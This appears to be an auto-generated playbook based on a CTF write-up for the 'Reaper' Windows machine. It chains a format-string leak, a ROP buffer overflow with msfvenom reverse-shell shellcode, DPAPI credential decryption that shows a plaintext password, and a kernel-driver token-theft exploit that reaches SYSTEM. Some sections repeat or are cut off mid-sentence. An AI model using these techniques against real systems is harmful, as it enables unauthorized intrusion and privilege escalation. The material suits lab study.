# Reaper

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F083C2D55ED5980F`
> Repository: hax1ng/machines
> Original path: Reaper/Reaper_writeup.md
> Source: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/Reaper/Reaper_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Reaper is a Windows binary exploitation machine featuring a custom key activation service vulnerable to both format string and buffer overflow attacks. The foothold requires chaining a format string info leak (ASLR bypass) with a stack buffer overflow ROP chain that calls VirtualAlloc to make the stack executable, then executes reverse shell shellcode. Privilege escalation involves decrypting a DPAPI-protected credential, then exploiting a kernel driver with arbitrary read/write to perform token theft for SYSTEM access.

## Concept

Reproduce the documented solution for Reaper and recover the flag.

## Objective

Reproduce the documented solution for Reaper and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 7/8 snippets parsed; none executed.

## Indicators

- Port Scanning
- Service Enumeration
- Exploitation — Step by Step
- Exploitation — Step by Step (command 2)

## Tools

nmap, netcat, python, file

## Phases

### recon: Port Scanning

Command: Key results:

```bash
nmap -sC -sV -p- $IP -oN scans/full_tcp.txt
```

### enumeration: Service Enumeration

FTP (port 21): Anonymous login revealed two files: dev_keys.txt contained three development keys in format XXX-XXXXX-XXX-XXXX-XXXX- with a note that activation was broken. dev_keysvc.exe was a 64-bit Windows PE binary — the service running on port 4141. Port 4141: A menu-driven service accepting keys for activation. Interacting with netcat showed options to set a key, activate it, or exit.

```bash
ftp $IP
# anonymous login
get dev_keys.txt
get dev_keysvc.exe
```

**Expected:** revealed two files: dev_keys.

### exploitation: Exploitation — Step by Step

Step 1: ASLR Bypass via Format String The %p format specifier at key positions 0-1 leaks the first snprintf vararg (r9 register), which contains a pointer to the "Checking key: " string at RVA 0x20660. Step 2: ROP Chain Construction With ASLR bypassed and DEP enabled, the ROP chain calls VirtualAlloc to make the current stack page RWX, then jumps to shellcode placed on the stack. Key gadgets (offsets from binary base): pop rbx; ret @ 0x20d9 xor rbx, rsp; ret @ 0x1fa0 — gets stack address into rb

```python
key = make_key("%p0-FE9A1-500-A270-", b"AA")
# Response: "Checking key: 00007FF7AD4A06600-FE9A1, Comment: AA"
binary_base = leaked_ptr - 0x20660  # e.g., 0x7FF7AD480000
```

### exploitation: Exploitation — Step by Step (command 2)

Step 1: ASLR Bypass via Format String The %p format specifier at key positions 0-1 leaks the first snprintf vararg (r9 register), which contains a pointer to the "Checking key: " string at RVA 0x20660. Step 2: ROP Chain Construction With ASLR bypassed and DEP enabled, the ROP chain calls VirtualAlloc to make the current stack page RWX, then jumps to shellcode placed on the stack. Key gadgets (offsets from binary base): pop rbx; ret @ 0x20d9 xor rbx, rsp; ret @ 0x1fa0 — gets stack address into rb

```python
# Generate shellcode
msfvenom -p windows/x64/shell_reverse_tcp LHOST={target_ip} LPORT=4444 EXITFUNC=thread -f raw

# Overflow: 80 bytes padding + 8 bytes saved RDI + ROP chain + NOP sled + shellcode
overflow = b'A'*80 + p64(0x4141414141414141) + rop + b'\x90'*16 + shellcode

# Set key and activate
key = make_key("100-FE9A1-500-A270-", overflow)
```

### exploitation: Getting a Shell

Perform the documented Getting a Shell step.

```bash
# Listener
nc -lvnp 4444

# Exploit sends key with overflow, activates it
# Shell connects back as reaper\keysvc
```

### exploitation: Getting a Shell (command 2)

Perform the documented Getting a Shell step.

Documented artifact:
C:\keysvc>whoami
reaper\keysvc

### recon: Discovery

The automation.txt file contained a DPAPI-encrypted credential (PowerShell ConvertTo-SecureString format).

```bash
type C:\Users\keysvc\Desktop\user.txt
# ''

type C:\Users\keysvc\automation.txt
# DPAPI-encrypted SecureString blob
```

### exploitation: Exploitation

Decrypted the DPAPI blob using PowerShell (DPAPI is per-user, so running as keysvc can decrypt it): Credential keysvc:CatWinterMist10 enables RDP access for a more stable session.

**Expected:** $ss = Get-Content C:\Users\keysvc\automation.txt | ConvertTo-SecureString
$ptr = [System.Runtime.InteropServices.Marshal]::SecureStringToBSTR($ss)
[System.Runtime.InteropServices.Marshal]::PtrToStringBSTR($ptr)
# Result: CatWinterMist10

### flag_recovery: Flag

Perform the documented Flag step.

```bash
type C:\Users\keysvc\Desktop\user.txt
```

### recon: Discovery

Reverse engineering reaper.sys revealed three IOCTLs on device \\.\Reaper: 0x80002003 (INIT): Allocates a 32-byte kernel pool buffer, copies user input (requires magic 0x6a55cc9e). Fields: magic, threadId, priority, pad, src_ptr, dst_ptr. 0x8000200b (COPY): Reads QWORD from [kernelBuf+0x10] (src) and writes to [kernelBuf+0x18] (dst) — arbitrary kernel QWORD copy. 0x80002007 (FREE): Frees the kernel buffer.

```bash
sc query reaper
# STATE: 4 RUNNING, TYPE: KERNEL_DRIVER

dir C:\driver\
# reaper.sys  8,432 bytes
```

**Expected:** revealed three IOCTLs on device \\.

### exploitation: Exploitation

Token theft: Copy the System process (PID 4) token to our process's EPROCESS token field. Windows 10 Build 19045 EPROCESS offsets: UniqueProcessId: +0x440 ActiveProcessLinks: +0x448 Token:  Step 1: Find EPROCESS addresses via NtQuerySystemInformation(SystemHandleInformation). Match our process by PID + handle value. Find System by PID 4 with handle value 4 (self-handle) and matching process object type. Step 2: INIT the driver with src = SystemEPROCESS + 0x4b8 and dst = MyEPROCESS + 0x4b8.

```c
// Key struct for SystemHandleInformation (24 bytes on x64):
typedef struct {
    USHORT UniqueProcessId;  // +0
    USHORT BackTraceIndex;   // +2
    UCHAR ObjectTypeIndex;   // +4
    UCHAR HandleAttributes;  // +5
    USHORT HandleValue;      // +6
    PVOID Object;            // +8 (EPROCESS pointer)
    ULONG GrantedAccess;     // +16
} HANDLE_ENTRY;              // total: 24 bytes

// NumberOfHandles (ULONG) at offset 0, entries start at offset 8 (with padding)
```

### exploitation: Exploitation (command 2)

Token theft: Copy the System process (PID 4) token to our process's EPROCESS token field. Windows 10 Build 19045 EPROCESS offsets: UniqueProcessId: +0x440 ActiveProcessLinks: +0x448 Token:  Step 1: Find EPROCESS addresses via NtQuerySystemInformation(SystemHandleInformation). Match our process by PID + handle value. Find System by PID 4 with handle value 4 (self-handle) and matching process object type. Step 2: INIT the driver with src = SystemEPROCESS + 0x4b8 and dst = MyEPROCESS + 0x4b8.

Documented artifact:
C:\keysvc>C:\Users\keysvc\privesc.exe
pid=1500 h=176
handles=27767
me=0xffffc78ab2b712c0 t=7
sys=0xffffc78ab1c5c080(h4)
OK

C:\keysvc>whoami
nt authority\system

## Lessons Learned

- Format string in Windows snprintf works for info leaks (%p) and even writes (%n), though %n crashed the process when writing to read-only memory
- The ROP chain using xor rbx, rsp to capture the stack address was elegant — no separate stack leak needed
- Building register values via repeated add r8, r9 (64 iterations of adding 0x40 = 0x1000) works when direct pop r8 gadgets don't exist
- mov rdx, r8; jmp rax is a hidden gadget that ropper misses (uses jmp not ret)
- Kernel driver exploitation requires precise struct alignment — a 4-byte offset error causes BSOD
- ExFreePoolWithTag(NULL) causes a kernel crash — always check before freeing
- NtQuerySystemInformation class 16 entries start at offset 8 (not 4) due to 8-byte alignment of the first HANDLE_ENTRY's PVOID field

## Source

- Repository: `hax1ng/machines`
- Path: `Reaper/Reaper_writeup.md`
- Commit: `dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081`
- URL: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/Reaper/Reaper_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
